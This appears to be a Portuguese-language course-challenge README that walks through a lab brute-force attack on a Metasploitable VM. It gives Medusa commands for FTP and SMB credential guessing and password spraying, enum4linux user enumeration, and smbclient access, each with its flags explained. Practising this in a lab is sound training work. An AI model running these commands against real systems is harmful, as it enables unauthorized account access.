# DesafioDIO-BruteForce

## Utilizar ferramentas do Kali Linux como Medusa para simular um ataque de penetração no Metasploitable

Criar Listas de Usuarios comuns e Senhas

Implementando nosso ataque com medusa
`medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6`

- -h Ip alvo
- -U informa a lista de usuarios
- -P informa a lista de senhas
- -M indica o ataque no serviço ftp
- -t configura para usar 6 threads

**o programa testar varias combinacoes com base a lista de usuarios de senhas ate conseguir ter sucesso**

**Saida**
![ScreenShot bruteforce no serviço ftp e obtivendo sucesso](imgs/screenshot-medusa-ftp-ataque.png)

## Depois de ter conseguir a senha e usuario pelo medusa, conseguimos ter acesso ao prompt do ftp

![entrando-no-propmt-do-ftp](imgs/entrando-no-propmt-do-ftp.png)

## Utilizando medusa para realizar um acesso forcado em formularios web

![formulário web (DVWA)](imgs/formulariowebDVWA.png)

## Ataque em cadeia e password Spraying

> Enumerando os Usuarios com enum4linux

`enum4linux -a 192.168.56.101`

![Enum4Linux output)](imgs/enum4linux1.png)
![Enum4Linux output)](imgs/enum4linux2.png)

`medusa -h 192.168.56.101 -U users.txt -P pass.txt -M smbnt -t 2 -T 50`

- -h IP alvo
- -U Lista de usuarios
- -P Lista de senhas fracas
- -M smbnt modulo especifico para ataques smb
- -t 2 duas threads simultanea
- -T 50 ate 50 hosts em paralelo

![smbclient)](imgs/smbclient.png)

**Acessando smbclient depois de descobrir a senha e login**

`smbclient -L //192.168.56.101 -U msfadmin`

![accessingsmbclient)](imgs/accessingsmbclient.png)
